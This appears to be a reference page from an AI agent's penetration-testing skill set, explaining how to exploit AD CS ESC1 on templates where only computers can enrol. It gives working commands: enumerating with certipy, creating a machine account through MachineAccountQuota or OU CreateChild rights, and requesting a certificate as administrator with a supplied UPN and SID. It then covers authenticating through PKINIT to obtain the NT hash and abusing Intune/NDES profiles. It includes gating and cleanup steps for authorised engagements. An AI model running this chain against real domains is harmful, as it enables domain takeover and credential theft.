# ADCS — ESC1 Where Only Computers Can Enroll

`certipy find -vulnerable` flags a template relative to the identity it is bound to: run as a user, it does not
flag a template with `Enrollee Supplies Subject: True` whose enrollment right is held by `Domain Computers` and by
no user. Such a template is still ESC1 — for a machine account.

## Reading the full `certipy find` output

Read the whole output, not only the `-vulnerable` view, and for every template with
`Enrollee Supplies Subject: True` list its enrollment principals (the per-template `Enrollment Rights` block):

```bash
/opt/tools/Certipy/venv/bin/certipy find -u "$USER@$DOMAIN" -p "$PASS" -dc-ip "$DC_IP" -text -json -output "certipy_$DOMAIN"
# text/JSON: per template, Enrollee Supplies Subject + the principals holding enrollment rights
```

A template whose enrollment principals are computer-only (`Domain Computers`, another computer group) is the
trigger. A request from an account without the right fails with `CERTSRV_E_TEMPLATE_DENIED`.

## Creating the machine account

Through `ms-DS-MachineAccountQuota` when it is non-zero (default 10; enum and abuse:
`skill_ref('ad-methodology', 'recon-objects')` § MachineAccountQuota) — the account lands in `CN=Computers`:

```bash
addcomputer.py -computer-name '<NAME>$' -computer-pass '<PASS>' -dc-host "$DC_HOST" -domain-netbios "$DOMAIN" "$DOMAIN/$USER:$PASS"
```

When the quota is 0 and `CN=Computers` refuses, through a CreateChild right for the computer class on an OU that an
identity you hold has — read the OU's ACL first, then create under that OU:

```bash
dacledit.py -action read -principal "$USER" -target-dn '<OU DN>' "$DOMAIN/$USER:$PASS"
addcomputer.py -method LDAPS -baseDN '<OU DN>' -computer-name '<NAME>$' -computer-pass '<PASS>' -dc-host "$DC_HOST" "$DOMAIN/$USER:$PASS"
```

The new account's `primaryGroupID` is 515 — `Domain Computers` — wherever it is created, so the template's
computer-only enrollment right applies to it in any container.

## Enrolling as `<NAME>$`

```bash
/opt/tools/Certipy/venv/bin/certipy req -u '<NAME>$@$DOMAIN' -p '<PASS>' -dc-ip "$DC_IP" -target "$CA_HOST" -ca "$CA" -template '<TEMPLATE>' -upn 'administrator@$DOMAIN' -sid "$ADMIN_SID"
```

The EKU decides what the certificate is for:

- Client Authentication (`1.3.6.1.5.5.7.3.2`), PKINIT Client Authentication, Smart Card Logon, Any Purpose or no EKU
  → PKINIT as the supplied principal (ESC1):
  `/opt/tools/Certipy/venv/bin/certipy auth -pfx '<NAME>.pfx' -dc-ip "$DC_IP"` (the UnPAC-the-Hash variant yields the
  NT hash — `references/adcs-relay-forgery.md`).
- Code Signing only (`1.3.6.1.5.5.7.3.3`) → no logon, but a signing certificate with an arbitrary subject, which
  defeats any control that trusts code by signer subject and issuing CA
  (`skill_ref('windows-host-methodology', 'signed-deployment')`).

An "Object SID mismatch" on request means strong mapping is enforced — the `-sid` above carries the target's SID,
as in ESC1 (`references/adcs-templates.md`).

## Gates & cleanup

The machine account is an object created on the target: creating AD objects is a `state-change` gate (as for a
phantom template, `references/adcs-ca-acl.md`). Register it with `record_fixture` **before** creating it, naming the
OU, the account name and the removal (delete the computer object and re-query its `sAMAccountName` expecting zero
results); the gate request names the returned `fx-N`. After creation, record its object identity with
`record_cleanup(id="fx-N", note=…)`, and mark that same fixture resolved only after removal is verified. An issued
certificate cannot be removed: name its serial in the cleanup note for revocation (issuance is logged, 4886/4887/4888,
naming the requester).

## A connector that enrols for the cloud: Intune, NDES

**Assumption:** a template only a service account may enrol is out of a user's reach. With
the Intune Certificate Connector (PKCS or SCEP/NDES), the connector or NDES account enrols and the
Intune certificate profile decides the subject.

**Signal:** a template with `Enrollee Supplies Subject` and client authentication whose enrollment
right is a connector or NDES service account: whoever controls the certificate profile gets a
certificate for any AD principal.
**Where:** NDES/connector servers and the profiles' SAN formats. A SAN built from a value a device
holder sets (`{{DeviceName}}` and the like) lets that holder name a domain controller, and a SCEP
request can carry the target's SID, so strong mapping accepts it.
**Test** (read-only): the `certipy find` output above; with read access to Intune, the certificate
profiles' SAN formats and who they target.
**Proof:** a certificate issued with another principal's name through the profile
(changing a profile or renaming a device is `state-change`, tenant in scope).
**Not it:** a profile whose names come only from attributes the holder cannot set.

## Next steps

- The same template reachable by a user enrollee → `references/adcs-templates.md` § ESC1 — Template Allows SAN + Client Auth.
- Machine-account abuse beyond AD CS (RBCD, Shadow Credentials, S4U) → `skill_ref('ad-methodology', 'recon-objects')` § MachineAccountQuota; RBCD and S4U → `skill_ref('ad-methodology', 'kerberos-delegation')`; Shadow Credentials → `references/adcs-shadow-credentials.md`.
